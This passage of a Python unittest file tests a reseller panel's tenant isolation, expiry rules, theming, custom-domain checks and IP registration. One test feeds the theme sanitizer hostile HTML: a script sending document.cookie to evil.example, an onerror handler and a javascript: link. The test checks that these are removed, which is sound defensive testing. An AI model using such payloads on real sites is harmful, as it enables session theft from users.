        self.assertEqual(resp["status"], 302, resp["body"][:300])
        dash = rc.get("/reseller")["body"]
        self.assertIn("BrandOne", dash)
        self.assertIn("Tenant A", dash)
        self.assertNotIn("Tenant B", dash)
        # No admin access with a reseller session.
        self.assertEqual(rc.get("/admin/dashboard")["status"], 302)
        self.assertEqual(rc.get("/admin/resellers")["status"], 302)
        # Create own user on the allowed node/plan.
        form = {"node_id": node_a, "customer": "Cust",
                "username": "ru1", "plan": "gaming",
                "registered_ip": "203.0.113.1",
                "traffic_cap_gb": "10", "max_clients": "2",
                "expires_at_input": ""}
        self.assertEqual(
            rc.post_form("/reseller/users/new", form)["status"], 302)
        # Disallowed node / plan / traffic cap / user cap.
        bad = dict(form, node_id=node_b, username="ru2")
        self.assertEqual(
            rc.post_form("/reseller/users/new", bad)["status"], 400)
        bad = dict(form, username="ru3", plan="bogus-plan",
                   traffic_cap_gb="1")
        self.assertEqual(
            rc.post_form("/reseller/users/new", bad)["status"], 400)
        bad = dict(form, username="ru4", traffic_cap_gb="10")
        self.assertEqual(
            rc.post_form("/reseller/users/new", bad)["status"], 400)
        # Round 20: same registered IP as ru1 on this node is a
        # conflict now, even for the same reseller.
        bad = dict(form, username="ru5", traffic_cap_gb="5")
        self.assertEqual(
            rc.post_form("/reseller/users/new", bad)["status"], 400)
        ok = dict(form, username="ru5", traffic_cap_gb="5",
                  registered_ip="203.0.113.2")
        self.assertEqual(
            rc.post_form("/reseller/users/new", ok)["status"], 302)
        bad = dict(form, username="ru6", traffic_cap_gb="1")
        self.assertEqual(
            rc.post_form("/reseller/users/new", bad)["status"], 400)
        # Config carries the reseller's users as effective.
        beat = json.loads(self.heartbeat(credential)["body"])
        mine = [u for u in beat["config"]["users"]
                if u["reseller_id"] == reseller["id"]]
        self.assertEqual({u["username"] for u in mine},
                         {"ru1", "ru5"})
        self.assertTrue(all(u["effective_enabled"] for u in mine))
        # Second reseller cannot see or touch the first one's users.
        self.make_reseller([node_a], username="reseller2",
                           brand_name="BrandTwo")
        rc2, resp = self.reseller_client("reseller2")
        self.assertEqual(resp["status"], 302)
        page2 = rc2.get("/reseller/users")["body"]
        self.assertNotIn("ru1", page2)
        user_id = mine[0]["user_id"]
        for action in ("disable", "delete", "extend"):
            resp = rc2.post_form(
                "/reseller/users/%s/%s" % (user_id, action), {})
            self.assertEqual(resp["status"], 404, action)
        # Owner can extend/disable/delete.
        self.assertEqual(rc.post_form(
            "/reseller/users/%s/extend" % user_id, {})["status"], 302)
        self.assertEqual(rc.post_form(
            "/reseller/users/%s/disable" % user_id, {})["status"], 302)
        beat = json.loads(self.heartbeat(credential)["body"])
        ru1 = [u for u in beat["config"]["users"]
               if u["username"] == "ru1"][0]
        self.assertFalse(ru1["effective_enabled"])
        # Round 3: extending an unlimited user keeps it unlimited.
        self.assertIsNone(ru1["expires_at"])
        # Disabling the reseller disables its users in next config
        # and blocks its login.
        self.client.post_form(
            "/admin/resellers/%s/disable" % reseller["id"], {})
        beat = json.loads(self.heartbeat(credential)["body"])
        ru5 = [u for u in beat["config"]["users"]
               if u["username"] == "ru5"][0]
        self.assertFalse(ru5["effective_enabled"])
        _, resp = self.reseller_client()
        self.assertEqual(resp["status"], 403)

    def test_reseller_expiry_and_brand_bot_settings(self):
        gateway_id, credential, data = self.joined_gateway()
        node_a = data["config"]["nodes"][0]["node_id"]
        from datetime import datetime, timedelta, timezone
        tehran = timezone(timedelta(hours=3, minutes=30))
        expiry = datetime.fromtimestamp(
            self.clock[0] + 86400, tehran).strftime("%Y-%m-%dT%H:%M")
        reseller = self.make_reseller([node_a],
                                      expires_at_input=expiry)
        rc, resp = self.reseller_client()
        self.assertEqual(resp["status"], 302)
        # Brand/bot settings: token stored encrypted, never shown.
        resp = rc.post_form("/reseller/settings", {
            "brand_name": "MyBrand", "neon_color": "#00ff88",
            "bot_username": "@MyBrandBot",
            "bot_token": "654321:another-fake-token", "password": "",
            "current_password": "password123"})
        self.assertEqual(resp["status"], 302, resp["body"][:300])
        page = rc.get("/reseller/settings")["body"]
        self.assertIn("MyBrand", page)
        self.assertNotIn("another-fake-token", page)
        row = self.db("SELECT * FROM resellers WHERE id=?",
                      (reseller["id"],))[0]
        self.assertNotIn("another-fake-token", row["bot_token_enc"])
        # User expiry is clamped to the reseller time cap.
        resp = rc.post_form("/reseller/users/new", {
            "node_id": node_a, "customer": "C", "username": "capuser",
            "plan": "gaming", "registered_ip": "",
            "traffic_cap_gb": "1", "max_clients": "1",
            "expires_at_input": ""})
        self.assertEqual(resp["status"], 302, resp["body"][:300])
        user = self.db("SELECT * FROM node_users WHERE username=?",
                       ("capuser",))[0]
        self.assertEqual(user["expires_at"], reseller["expires_at"])
        # After reseller expiry: login blocked, user not effective.
        self.clock[0] += 2 * 86400
        _, resp = self.reseller_client()
        self.assertEqual(resp["status"], 403)
        beat = json.loads(self.heartbeat(credential)["body"])
        capuser = [u for u in beat["config"]["users"]
                   if u["username"] == "capuser"][0]
        self.assertFalse(capuser["effective_enabled"])

    def test_public_brand_is_rmd_panel_and_legacy_hidden(self):
        from test_panel_host import Client
        fresh = Client(self.client.app)
        body = fresh.get("/login")["body"]
        self.assertIn("RMD PANEL", body)
        self.assertNotIn("RAMBOD PANEL", body)
        dash = self.client.get("/admin/dashboard")["body"]
        self.assertIn("RMD PANEL", dash)
        self.assertNotIn("RAMBOD PANEL", dash)
        # Main nav only; removed legacy routes stay closed.
        for href in ("/admin/nodes", "/admin/users",
                     "/admin/resellers", "/admin/sales",
                     "/admin/settings"):
            self.assertIn('href="%s"' % href, dash)
        nav = dash.split('class="side-nav"', 1)[1].split("</nav>", 1)[0]
        self.assertNotIn("/admin/retired-model", nav)
        self.assertEqual(self.client.get("/admin/retired-model")["status"],
                         404)
        self.assertEqual(self.client.get("/admin/orders")["status"],
                         404)
        self.assertEqual(self.client.get("/admin/users")["status"], 200)
        self.assertEqual(
            self.client.get("/admin/resellers")["status"], 200)

    def test_font_and_responsive_css_contract(self):
        import app as master
        css = master.CSS
        # Self-hosted Vazirmatn, tabular numbers, no FA letter-spacing.
        self.assertIn("@font-face{font-family:'Vazirmatn'", css)
        self.assertIn("url('/assets/vazirmatn-var.woff2')", css)
        self.assertIn("font-variant-numeric:tabular-nums", css)
        self.assertIn("[dir=rtl] *{letter-spacing:0!important}", css)
        self.assertIn("line-height:1.8", css)
        # No horizontal scroll / bottom nav does not cover content /
        # tables become cards / modal sheet inside the viewport.
        self.assertIn("html,body{overflow-x:clip;max-width:100%}", css)
        self.assertIn(
            "main{padding:16px 12px calc(104px + "
            "env(safe-area-inset-bottom))}", css)
        self.assertIn("table,tbody,thead{display:block;width:100%}",
                      css)
        self.assertIn(".modal-box{max-width:min(560px,"
                      "calc(100vw - 32px))}", css)
        self.assertIn(".side-nav a span{max-width:100%", css)
        # Every main section renders in both languages with viewport.
        for path in ("/admin/dashboard", "/admin/nodes",
                     "/admin/users", "/admin/resellers",
                     "/admin/sales", "/admin/settings"):
            for lang, direction in (("fa", "rtl"), ("en", "ltr")):
                self.client.get("/lang/" + lang)
                resp = self.client.get(path)
                self.assertEqual(resp["status"], 200, path)
                self.assertIn('dir="%s"' % direction, resp["body"])
                self.assertIn('name="viewport"', resp["body"])


    def test_migration_from_previous_node_schema(self):
        # DB created by the previous iteration (no approval/reseller
        # columns) must upgrade in place without losing the gateway.
        import base64
        import tempfile
        from test_panel_host import ADMIN_PASSWORD
        from app import create_app, hash_password
        tmp = tempfile.mkdtemp(prefix="wpd-node-migration-")
        self.addCleanup(shutil.rmtree, tmp, ignore_errors=True)
        db = os.path.join(tmp, "panel.db")
        conn = sqlite3.connect(db)
        conn.executescript(
            "CREATE TABLE gateways (id TEXT PRIMARY KEY, name TEXT "
            "NOT NULL, enabled INTEGER NOT NULL DEFAULT 1, "
            "credential_hash TEXT NOT NULL DEFAULT '', instance_id "
            "TEXT NOT NULL DEFAULT '', domain TEXT NOT NULL DEFAULT "
            "'', server_ip TEXT NOT NULL DEFAULT '', version TEXT NOT "
            "NULL DEFAULT '', last_reported_domain TEXT NOT NULL "
            "DEFAULT '', last_reported_ip TEXT NOT NULL DEFAULT '', "
            "last_client_count INTEGER, usage_bytes INTEGER, "
            "last_reported_status TEXT NOT NULL DEFAULT '', "
            "config_version INTEGER NOT NULL DEFAULT 1, joined_at "
            "INTEGER, last_heartbeat_at INTEGER, created_at INTEGER "
            "NOT NULL, updated_at INTEGER NOT NULL);"
            "CREATE TABLE nodes (id TEXT PRIMARY KEY, gateway_id TEXT "
            "NOT NULL, tenant_id TEXT NOT NULL UNIQUE, name TEXT NOT "
            "NULL, enabled INTEGER NOT NULL DEFAULT 1, plan TEXT NOT "
            "NULL DEFAULT 'combined', sni_domains TEXT NOT NULL "
            "DEFAULT '[]', registered_user_ips TEXT NOT NULL DEFAULT "
            "'[]', last_client_count INTEGER, usage_bytes INTEGER, "
            "created_at INTEGER NOT NULL, updated_at INTEGER NOT NULL);"
            "CREATE TABLE node_users (id TEXT PRIMARY KEY, node_id "
            "TEXT NOT NULL, customer TEXT NOT NULL DEFAULT '', "
            "username TEXT NOT NULL, plan TEXT NOT NULL DEFAULT "
            "'combined', registered_ip TEXT NOT NULL DEFAULT '', "
            "traffic_cap_bytes INTEGER NOT NULL DEFAULT 0, "
            "max_clients INTEGER NOT NULL DEFAULT 0, expires_at "
            "INTEGER, enabled INTEGER NOT NULL DEFAULT 1, "
            "usage_bytes INTEGER, last_client_count INTEGER, "
            "created_at INTEGER NOT NULL, updated_at INTEGER NOT "
            "NULL, UNIQUE(node_id, username));")
        conn.execute(
            "INSERT INTO gateways(id,name,credential_hash,created_at,"
            "updated_at) VALUES('gw-old','old-gw','abc123',1,1)")
        conn.commit()
        conn.close()
        create_app({
            "db_path": db,
            "admin_password_hash": hash_password(
                ADMIN_PASSWORD, iterations=1000),
            "setup_token": "", "cookie_secure": "1"})
        conn = sqlite3.connect(db)
        row = conn.execute(
            "SELECT approval_status FROM gateways WHERE id='gw-old'"
        ).fetchone()
        self.assertEqual(row[0], "approved")
        cols = [r[1] for r in conn.execute(
            "PRAGMA table_info(node_users)")]
        self.assertIn("reseller_id", cols)
        conn.close()


    def test_approved_gateway_without_manual_node_is_selectable(self):
        gateway_id, code, _ = self.create_gateway("host")
        resp = self.join(code)
        provisional = json.loads(resp["body"])["credential"]
        self.approve_and_final(gateway_id, provisional)
        self.assertEqual(len(self.db("SELECT * FROM nodes")), 1)
        page = self.client.get("/admin/users")["body"]
        self.assertIn("host", page)
        self.assertNotIn("هنوز نودی وصل نشده است", page)


class SubscriptionThemeDomainTest(unittest.TestCase):
    """Reseller subscription theme/domain + template converter."""

    # Reuse the node-mode helpers without inheriting its test cases.
    db = NodeModeTest.db
    create_gateway = NodeModeTest.create_gateway
    add_logical = NodeModeTest.add_logical
    join = NodeModeTest.join
    heartbeat = NodeModeTest.heartbeat
    joined_gateway = NodeModeTest.joined_gateway
    approve_and_final = NodeModeTest.approve_and_final
    add_user = NodeModeTest.add_user
    make_reseller = NodeModeTest.make_reseller
    reseller_client = NodeModeTest.reseller_client

    def setUp(self):
        self.clock = [1_800_000_000]
        self.txt_records = {}
        self.client = make_client(
            self, now_fn=lambda: self.clock[0],
            dns_record_resolver=lambda name, rtype: (
                self.txt_records.get(name, []) if rtype == "TXT"
                else ["panel.real.example"] if rtype == "CNAME"
                else []),
            tls_checker=lambda domain: True,
            theme_fetcher=lambda url: (
                "<html><body><h1>{{ user.username }}</h1>"
                "<script>alert(1)</script></body></html>"))
        login(self.client)
        gateway_id, credential, data = self.joined_gateway()
        self.node_a = data["config"]["nodes"][0]["node_id"]
        self.reseller = self.make_reseller([self.node_a])
        self.rc, resp = self.reseller_client()
        self.assertEqual(resp["status"], 302)
        form = {"node_id": self.node_a, "customer": "Cust",
                "username": "ru1", "plan": "gaming",
                "traffic_cap_gb": "10", "max_clients": "2",
                "expires_at_input": ""}
        self.assertEqual(
            self.rc.post_form("/reseller/users/new", form)["status"],
            302)
        # Simulate an IP the user already registered from the sub link.
        conn = sqlite3.connect(self.client.db_path)
        conn.execute(
            "UPDATE node_users SET registered_ip='203.0.113.1' "
            "WHERE username='ru1'")
        conn.commit()
        conn.close()
        users_page = self.rc.get("/reseller/users")["body"]
        match = re.search(r"/sub/(rmd_sub_[A-Za-z0-9_-]+)", users_page)
        self.assertIsNotNone(match, users_page[:600])
        self.sub_token = match.group(1)

    def settings_form(self, **fields):
        form = {"brand_name": "BrandOne", "sub_slogan": "Fast DNS",
                "neon_color": "#22d3ee", "sub_bg_color": "#07090b",
                "sub_theme_mode": "dark", "sub_logo_data": "",
                "sub_domain": "", "bot_username": "@BrandOneBot",
                "bot_token": "", "password": ""}
        form.update(fields)
        return self.rc.post_form("/reseller/settings", form)

    def test_theme_personalization_and_subscription_page(self):
        import base64 as b64
        png = b64.b64encode(
            b"\x89PNG\r\n\x1a\n" + b"\x00" * 32).decode()
        resp = self.settings_form(
            brand_name="Brand<One>", sub_slogan="<b>Fast</b> DNS",
            sub_logo_data="data:image/png;base64," + png)
        self.assertEqual(resp["status"], 302, resp["body"][:400])
        page = self.client.get("/sub/" + self.sub_token)
        self.assertEqual(page["status"], 200)
        self.assertIn("Brand&lt;One&gt;", page["body"])
        self.assertNotIn("<b>Fast</b>", page["body"])
        self.assertIn("ru1", page["body"])
        self.assertIn("Vazirmatn", page["body"])
        # Bad logo (SVG / wrong magic) is rejected.
        resp = self.settings_form(
            sub_logo_data="data:image/svg+xml;base64,PHN2Zz4=")
        self.assertEqual(resp["status"], 400)
        resp = self.settings_form(
            sub_logo_data="data:image/png;base64,"
            + b64.b64encode(b"not-a-png").decode())
        self.assertEqual(resp["status"], 400)
        # Unknown token 404s; token hash only at rest.
        self.assertEqual(self.client.get("/sub/rmd_sub_nope")["status"],
                         404)
        row = self.db("SELECT * FROM node_users WHERE username='ru1'")[0]
        self.assertNotIn(self.sub_token, row["sub_token_hash"])
        self.assertNotIn(self.sub_token, row["sub_token_enc"])

    def test_custom_domain_verify_isolation_and_lock(self):
        resp = self.settings_form(sub_domain="sub.brandone.example")
        self.assertEqual(resp["status"], 302, resp["body"][:400])
        row = self.db("SELECT * FROM resellers WHERE id=?",
                      (self.reseller["id"],))[0]
        self.assertEqual(row["sub_domain_status"], "pending")
        token = row["sub_domain_token"]
        self.assertTrue(token)
        # Pending domain does not serve; main-host link still works.
        host = {"Host": "sub.brandone.example"}
        self.assertEqual(self.client.request(
            "GET", "/sub/" + self.sub_token, headers=host)["status"],
            404)
        self.assertEqual(
            self.client.get("/sub/" + self.sub_token)["status"], 200)
        # Wrong TXT -> failed; right TXT -> verified + TLS active.
        self.assertEqual(self.rc.post_form(
            "/reseller/settings/check-domain", {})["status"], 302)
        row = self.db("SELECT * FROM resellers WHERE id=?",
                      (self.reseller["id"],))[0]
        self.assertEqual(row["sub_domain_status"], "failed")
        self.txt_records["_rmd-verify.sub.brandone.example"] = [token]
        # Round 14: verified also needs CNAME+TLS; point the
        # panel domain at the CNAME target the resolver returns.
        self.client.app.panel_app.cfg["central_url"] = (
            "https://panel.real.example")
        import app as master
        conn = sqlite3.connect(self.client.db_path)
        conn.row_factory = sqlite3.Row
        master.run_domain_check(
            self.client.app.panel_app, conn,
            master.get_reseller(conn, self.reseller["id"]))
        conn.commit()
        conn.close()
        self.client.app.panel_app.cfg["central_url"] = (
            "https://panel.example.com")
        row = self.db("SELECT * FROM resellers WHERE id=?",
                      (self.reseller["id"],))[0]
        self.assertEqual(row["sub_domain_status"], "verified")
        self.assertEqual(row["sub_tls_status"], "active")
        page = self.client.request(
            "GET", "/sub/" + self.sub_token, headers=host)
        self.assertEqual(page["status"], 200)
        self.assertIn("BrandOne", page["body"])
        # Admin/reseller login closed on the custom domain.
        self.assertEqual(self.client.request(
            "GET", "/login", headers=host)["status"], 404)
        self.assertEqual(self.client.request(
            "GET", "/admin/dashboard", headers=host)["status"], 404)
        # Another reseller cannot claim the same domain, and its user
        # is not served on this domain.
        self.make_reseller([self.node_a], username="reseller2",
                           brand_name="BrandTwo")
        rc2, _ = self.reseller_client("reseller2")
        form = {"brand_name": "BrandTwo", "sub_slogan": "",
                "neon_color": "#22d3ee", "sub_bg_color": "#07090b",
                "sub_theme_mode": "dark", "sub_logo_data": "",
                "sub_domain": "sub.brandone.example",
                "bot_username": "", "bot_token": "", "password": ""}
        self.assertEqual(
            rc2.post_form("/reseller/settings", form)["status"], 400)
        # Central/connect domains cannot be claimed.
        resp = self.settings_form(sub_domain="panel.example.com")
        self.assertEqual(resp["status"], 400)
        # Admin lock blocks theme/domain changes; reset clears them.
        conn = sqlite3.connect(self.client.db_path)
        conn.execute("UPDATE resellers SET sub_locked=1 WHERE id=?",
                     (self.reseller["id"],))
        conn.commit()
        conn.close()
        resp = self.settings_form(sub_slogan="Changed",
                                  sub_domain="sub.brandone.example")
        self.assertEqual(resp["status"], 400)
        resp = self.client.post_form(
            "/admin/resellers/%s/reset-theme" % self.reseller["id"], {})
        self.assertEqual(resp["status"], 302)
        row = self.db("SELECT * FROM resellers WHERE id=?",
                      (self.reseller["id"],))[0]
        self.assertIsNone(row["sub_domain"])
        self.assertEqual(row["sub_slogan"], "")

    def test_imported_subscription_theme_converter_sanitizes_and_maps(self):
        html = (
            "<html><head><style>@import url(https://evil.example/x.css);"
            "body{background:#000}</style></head><body>"
            "<h1>{{ user.username }}</h1>"
            "<p>{{ user.used_traffic }} / {{ user.data_limit }}</p>"
            "<p>{{ user.expire }} {{ user.status }} "
            "{{ user.subscription_url }} {{ unknown.thing }}</p>"
            "<script>fetch('https://evil.example/'+document.cookie)"
            "</script>"
            "<img src=\"https://evil.example/x.png\" "
            "onerror=\"alert(1)\">"
            "<a href=\"javascript:alert(1)\">x</a>"
            "{% for link in user.links %}<p>{{ link }}</p>{% endfor %}"
            "</body></html>")
        resp = self.rc.post_form(
            "/reseller/themes",
            {"theme_name": "Imported", "theme_html": html,
             "theme_file_data": "", "theme_github_url": ""})
        self.assertEqual(resp["status"], 200, resp["body"][:400])
        self.assertIn("user.username-&gt;username", resp["body"])
        self.assertIn("unknown.thing", resp["body"])
        theme = self.db("SELECT * FROM sub_themes")[0]
        self.assertIn("{{username}}", theme["html"])
        self.assertNotIn("<script", theme["html"])
        self.assertNotIn("evil.example", theme["html"])
        self.assertNotIn("onerror", theme["html"])
        self.assertNotIn("javascript:", theme["html"])
        # Preview is sandboxed; activate applies to own users only.
        preview = self.rc.get(
            "/reseller/themes/%s/preview" % theme["id"])
        self.assertEqual(preview["status"], 200)
        # Round 3: preview sample is fabricated, never a real user.
        self.assertIn("sample-user", preview["body"])
        self.assertNotIn("ru1", preview["body"])
        csp = " ".join(v for k, v in preview["headers"]
                       if k.lower() == "content-security-policy")
        self.assertIn("sandbox", csp)
        self.assertEqual(self.rc.post_form(
            "/reseller/themes/%s/activate" % theme["id"],
            {})["status"], 302)
        page = self.client.get("/sub/" + self.sub_token)
        self.assertIn("ru1", page["body"])
        self.assertNotIn("evil.example", page["body"])
        # Round 81: reseller export is brand-neutral (no
        # master brand leak); format marker is plain THEME-1.
        export = self.rc.get("/reseller/themes/%s/export" % theme["id"])
        self.assertIn('"format": "THEME-1"', export["body"])
        self.assertNotIn("RMD", export["body"])
        # Another reseller cannot preview/activate this theme.
        self.make_reseller([self.node_a], username="reseller2",
                           brand_name="BrandTwo")
        rc2, _ = self.reseller_client("reseller2")
        self.assertEqual(rc2.get(
            "/reseller/themes/%s/preview" % theme["id"])["status"], 404)
        # Revert returns to the default themed page.
        self.assertEqual(self.rc.post_form(
            "/reseller/themes/revert/revert", {})["status"], 302)
        page = self.client.get("/sub/" + self.sub_token)
        self.assertIn("BrandOne", page["body"])

    def test_theme_zip_and_github_import(self):
        import base64 as b64
        import io
        import zipfile
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as archive:
            archive.writestr(
                "index.html",
                "<html><body>{{ user.username }}"
                "<script>alert(1)</script></body></html>")
            archive.writestr("style.css", "body{color:#0ff}")
        data_url = "data:application/zip;base64," + b64.b64encode(
            buffer.getvalue()).decode()
        resp = self.client.post_form(
            "/admin/themes",
            {"theme_name": "Zipped", "theme_html": "",
             "theme_file_data": data_url, "theme_github_url": ""})
        self.assertEqual(resp["status"], 200, resp["body"][:400])
        theme = self.db("SELECT * FROM sub_themes WHERE name='Zipped'")[0]
        self.assertIn("{{username}}", theme["html"])
        self.assertIn("color:#0ff", theme["html"])
        self.assertNotIn("<script", theme["html"])
        resp = self.client.post_form(
            "/admin/themes",
            {"theme_name": "FromGitHub", "theme_html": "",
             "theme_file_data": "",
             "theme_github_url":
             "https://github.com/owner/repo/blob/main/index.html"})
        self.assertEqual(resp["status"], 200, resp["body"][:400])
        theme = self.db(
            "SELECT * FROM sub_themes WHERE name='FromGitHub'")[0]
        self.assertIn("{{username}}", theme["html"])
        self.assertNotIn("<script", theme["html"])

    def test_builtin_gallery_admin_and_reseller(self):
        gallery = self.client.get("/admin/themes")["body"]
        self.assertEqual(gallery.count("/builtin/"), 36)
        keys = ("liquid-glass-dark", "liquid-glass-light",
                "dashboard-tabs", "gaming-neon", "minimal-white",
                "terminal", "live-clock", "big-status",
                "sidebar-pro", "ocean-wave", "royal-gold",
                "rose-neon")
        for key in keys:
            preview = self.client.get(
                "/admin/themes/builtin/%s/preview" % key)
            self.assertEqual(preview["status"], 200, key)
            body = preview["body"]
            self.assertIn("Vazirmatn", body)
            self.assertIn("tabular-nums", body)
            # Rich components in every family: ring, DNS copy,
            # IP registration form, guide, no external requests.
            self.assertIn("ring", body)
            self.assertIn("data-copy", body)
            self.assertIn("reg_password", body)
            # No external requests; the sample DoH URL is copyable
            # text, not a fetched resource.
            self.assertNotIn("https://", body.replace(
                "HTTPS/SNI", "").replace(
                "https://gw.example.com/dns-query", ""))
        tabs = self.client.get(
            "/admin/themes/builtin/dashboard-tabs/preview")["body"]
        self.assertIn("tab-status", tabs)
        clock = self.client.get(
            "/admin/themes/builtin/live-clock/preview")["body"]
        self.assertIn("live-clock", clock)
        sidebar = self.client.get(
            "/admin/themes/builtin/sidebar-pro/preview")["body"]
        self.assertIn("bottom-nav", sidebar)
        # Reseller activates a gallery theme for own users only.
        self.assertEqual(self.rc.post_form(
            "/reseller/themes/builtin/gaming-neon/activate",
            {})["status"], 302)
        page = self.client.get("/sub/" + self.sub_token)["body"]
        self.assertIn("#0b0618", page)
        self.assertIn("BrandOne", page)
        # Admin assigns + locks a different theme for this reseller.
        self.assertEqual(self.client.post_form(
            "/admin/themes/assign",
            {"reseller_id": self.reseller["id"],
             "theme_id": "builtin:royal-gold",
             "lock": "1"})["status"], 302)
        page = self.client.get("/sub/" + self.sub_token)["body"]
        self.assertIn("#0a0805", page)
        self.assertEqual(self.rc.post_form(
            "/reseller/themes/builtin/minimal-white/activate",
            {})["status"], 400)
        # Admin sees and can disable/delete a reseller custom theme.
        self.assertEqual(self.client.post_form(
            "/admin/resellers/%s/reset-theme" % self.reseller["id"],
            {})["status"], 302)
        resp = self.rc.post_form(
            "/reseller/themes",
            {"theme_name": "Mine",
             "theme_html": "<p>{{ user.username }}</p>",
             "theme_file_data": "", "theme_github_url": ""})
        self.assertEqual(resp["status"], 200)
        theme = self.db(
            "SELECT * FROM sub_themes WHERE name='Mine'")[0]
        admin_page = self.client.get("/admin/themes?tab=import")["body"]
        self.assertIn("Mine", admin_page)
        self.assertEqual(self.client.get(
            "/admin/themes/reseller/%s/preview" % theme["id"]
        )["status"], 200)
        self.assertEqual(self.client.post_form(
            "/admin/themes/reseller/%s/delete" % theme["id"],
            {})["status"], 302)
        self.assertEqual(
            self.db("SELECT * FROM sub_themes WHERE id=?",
                    (theme["id"],)), [])

    def test_register_ip_with_password_and_form_everywhere(self):
        # Owner sees the registration password in the edit modal.
        users_page = self.rc.get("/reseller/users")["body"]
        match = re.search(
            r"IP registration password|رمز ثبت IP", users_page)
        self.assertIsNotNone(match)
        row = self.db(
            "SELECT * FROM node_users WHERE username='ru1'")[0]
        self.assertTrue(row["reg_password_hash"])
        self.assertNotIn(row["reg_password_hash"],
                         row["reg_password_enc"])
        # Extract the raw password shown to the owner.
        pw_match = re.search(
            r'(?:IP registration password|رمز ثبت IP)</label>\s*'
            r'<input[^>]*value="([A-Za-z0-9_-]{8,})"',
            users_page)
        self.assertIsNotNone(pw_match, users_page[:800])
        password = pw_match.group(1)
        # Subscription page shows status/plan/DNS/IPs + form + button.
        page = self.client.get("/sub/" + self.sub_token)["body"]
        for needle in ("ru1", "203.0.113.1",
                       "198.51.100.7", "reg_password",
                       "/register-ip", "guide-steps"):
            self.assertIn(needle, page)
        # No technical terms for the buyer.
        for banned in ("DNS 53", "SNI", "443", "gateway", "heartbeat"):
            self.assertNotIn(banned, page)
        self.assertTrue("Register my IP" in page
                        or "ثبت IP من" in page)
        # Wrong password: 403, IP unchanged.
        resp = self.client.post_form(
            "/sub/%s/register-ip" % self.sub_token,
            {"reg_password": "wrong-password"}, csrf=False)
        self.assertEqual(resp["status"], 403)
        row = self.db(
            "SELECT * FROM node_users WHERE username='ru1'")[0]
        self.assertEqual(row["registered_ip"], "203.0.113.1")
        # Correct password: current IP registered + config bumped.
        before = self.db("SELECT config_version FROM gateways")[0]
        resp = self.client.post_form(
            "/sub/%s/register-ip" % self.sub_token,
            {"reg_password": password}, csrf=False)
        self.assertEqual(resp["status"], 200, resp["body"][:400])
        row = self.db(
            "SELECT * FROM node_users WHERE username='ru1'")[0]
        # max_clients=5: the new IP is added, the old one kept.
        self.assertEqual(row["registered_ip"],
                         "203.0.113.1,198.51.100.7")
        after = self.db("SELECT config_version FROM gateways")[0]
        self.assertGreater(after["config_version"],
                           before["config_version"])
        # Converted/custom theme page also carries the standard form.
        self.rc.post_form(
            "/reseller/themes",
            {"theme_name": "CustomForm",
             "theme_html": "<html><body><h1>{{ user.username }}</h1>"
                           "</body></html>",
             "theme_file_data": "", "theme_github_url": ""})
        theme = self.db(
            "SELECT * FROM sub_themes WHERE name='CustomForm'")[0]
        self.rc.post_form(
            "/reseller/themes/%s/activate" % theme["id"], {})
        page = self.client.get("/sub/" + self.sub_token)["body"]
        self.assertIn("reg_password", page)
        self.assertTrue("Register my IP" in page
                        or "ثبت IP من" in page)
        # Builtin preview is embeddable same-origin (gallery iframe).
        preview = self.client.get(
            "/admin/themes/builtin/liquid-glass-dark/preview")
        headers = {k.lower(): v for k, v in preview["headers"]}
        self.assertEqual(headers.get("x-frame-options"), "SAMEORIGIN")
        self.assertIn("frame-ancestors 'self'",
                      headers.get("content-security-policy", ""))

    def test_closed_dropdown_menu_cannot_overflow_mobile(self):
        page = self.client.get("/admin/nodes")["body"]
        self.assertIn("details:not([open])>.menu{display:none}", page)


if __name__ == "__main__":
    unittest.main()
